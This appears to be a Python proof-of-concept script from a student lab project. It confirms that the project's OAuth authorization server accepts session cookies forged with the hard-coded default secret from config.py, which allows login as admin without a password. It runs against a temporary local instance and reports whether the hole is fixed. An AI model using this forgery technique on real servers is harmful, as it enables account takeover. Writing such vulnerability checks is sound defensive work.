"""PoC подтверждения уязвимости: подделка сессии Authorization Server по секрету из исходного кода.

Сценарий: злоумышленник знает значение SECRET по умолчанию из authorization_server/config.py
(CWE-798 Use of Hard-coded Credentials, CWE-1188 Initialization of a Resource with an
Insecure Default) и подписывает им cookie auth_session от имени пользователя с id=1 (admin).
Вход по паролю не выполняется.

Запуск из корня проекта:  python sast/poc_session_forgery.py
Код возврата: 0 — подделанная cookie отклонена (уязвимости нет); 1 — обход входа выполнен.
База данных и хранилище ключей создаются во временном каталоге и не затрагивают файлы проекта.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import secrets
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import httpx
import itsdangerous

ROOT_DIR = Path(__file__).resolve().parents[1]
SECRET_FROM_SOURCE = "dev-only-session-secret-change-me-in-env-file-0123456789abcdef"
SESSION_COOKIE = "auth_session"
CLIENT_ID = "university-client"
REDIRECT_URI = "https://oauth.pstmn.io/v1/callback"
SCOPES = "openid profile api.read"


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


def _wait_healthy(url: str, process: subprocess.Popen, log_path: Path) -> None:
    deadline = time.time() + 30
    while time.time() < deadline:
        if process.poll() is not None:
            raise RuntimeError(f"Сервер завершился при запуске:\n{log_path.read_text(encoding='utf-8', errors='replace')}")
        try:
            if httpx.get(f"{url}/health", timeout=1.0).status_code == 200:
                return
        except httpx.HTTPError:
            pass
        time.sleep(0.2)
    raise RuntimeError(f"Сервер {url} не стал доступен за 30 секунд")


def _forge_session_cookie(secret: str, session: dict) -> str:
    """Повторяет формат Starlette SessionMiddleware: b64(json) + TimestampSigner(secret)."""
    payload = base64.b64encode(json.dumps(session).encode("utf-8"))
    return itsdangerous.TimestampSigner(secret).sign(payload).decode("utf-8")


def main() -> int:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8")

    tmp_dir = Path(tempfile.mkdtemp(prefix="lab6_poc_"))
    port = _free_port()
    issuer = f"http://127.0.0.1:{port}"

    # Сервер запускается БЕЗ AUTH_SESSION_SECRET и без .env — используются значения по умолчанию из config.py.
    env = os.environ.copy()
    env.pop("AUTH_SESSION_SECRET", None)
    env.update(
        {
            "PYTHONUNBUFFERED": "1",
            "AUTH_PORT": str(port),
            "AUTH_ISSUER": issuer,
            "AUTH_DATABASE_URL": f"sqlite:///{(tmp_dir / 'auth.db').as_posix()}",
            "AUTH_KEYSTORE_PATH": str(tmp_dir / "auth_signing_key.p12"),
        }
    )
    log_path = tmp_dir / "auth_server.log"
    log = log_path.open("w", encoding="utf-8")
    process = subprocess.Popen(
        [sys.executable, "-m", "uvicorn", "authorization_server.main:app", "--host", "127.0.0.1", "--port", str(port)],
        cwd=ROOT_DIR,
        env=env,
        stdout=log,
        stderr=subprocess.STDOUT,
    )
    try:
        _wait_healthy(issuer, process, log_path)
        print(f"[+] Authorization Server запущен: {issuer} (AUTH_SESSION_SECRET не задан)")

        verifier = secrets.token_urlsafe(64)
        challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode("ascii")).digest()).rstrip(b"=").decode()
        params = {
            "response_type": "code",
            "client_id": CLIENT_ID,
            "redirect_uri": REDIRECT_URI,
            "scope": SCOPES,
            "state": secrets.token_urlsafe(16),
            "code_challenge": challenge,
            "code_challenge_method": "S256",
        }

        response = httpx.get(f"{issuer}/oauth2/authorize", params=params, timeout=10)
        login_form = 'action="/login"' in response.text
        print(f"[1] GET /oauth2/authorize без cookie          -> HTTP {response.status_code}, "
              f"{'форма входа (пользователь не аутентифицирован)' if login_form else 'иное'}")

        forged_session = {
            "user_id": 1,
            "csrf_token": secrets.token_urlsafe(32),
            "auth_time": int(time.time()),
            "consents": [f"1:{CLIENT_ID}:{' '.join(sorted(SCOPES.split()))}"],
        }
        cookie = _forge_session_cookie(SECRET_FROM_SOURCE, forged_session)
        print(f"[2] Cookie {SESSION_COOKIE} подписана секретом из config.py: {SECRET_FROM_SOURCE[:28]}...")

        response = httpx.get(
            f"{issuer}/oauth2/authorize",
            params=params,
            cookies={SESSION_COOKIE: cookie},
            timeout=10,
            follow_redirects=False,
        )
        location = response.headers.get("location", "")
        print(f"[3] GET /oauth2/authorize с подделанной cookie -> HTTP {response.status_code}")

        code = parse_qs(urlsplit(location).query).get("code", [None])[0]
        if response.status_code != 302 or not code:
            print(f"    Location: {location or '-'}")
            print("    Подделанная сессия не принята: код авторизации не выдан.")
            print("\nИТОГ: cookie отклонена, обход входа НЕ возможен (уязвимость устранена).")
            return 0

        print(f"    Location: {location.split('?')[0]}?code=<{len(code)} симв.>&state=... — код авторизации ВЫДАН без пароля")
        response = httpx.post(
            f"{issuer}/oauth2/token",
            data={
                "grant_type": "authorization_code",
                "client_id": CLIENT_ID,
                "code": code,
                "redirect_uri": REDIRECT_URI,
                "code_verifier": verifier,
            },
            timeout=10,
        )
        print(f"[4] POST /oauth2/token (code + code_verifier)  -> HTTP {response.status_code}")
        if response.status_code != 200:
            print(f"    {response.text[:200]}")
            print("\nИТОГ: токен не получен.")
            return 0
        access_token = response.json()["access_token"]
        print(f"    access_token получен ({len(access_token)} симв.)")

        response = httpx.get(f"{issuer}/userinfo", headers={"Authorization": f"Bearer {access_token}"}, timeout=10)
        print(f"[5] GET /userinfo с полученным токеном          -> HTTP {response.status_code}")
        print(f"    {json.dumps(response.json(), ensure_ascii=False)}")
        print("\nИТОГ: УЯЗВИМОСТЬ ПОДТВЕРЖДЕНА — выполнен обход входа под учётной записью admin без пароля.")
        return 1
    finally:
        if process.poll() is None:
            process.terminate()
            try:
                process.wait(timeout=8)
            except subprocess.TimeoutExpired:
                process.kill()
        log.close()


if __name__ == "__main__":
    raise SystemExit(main())
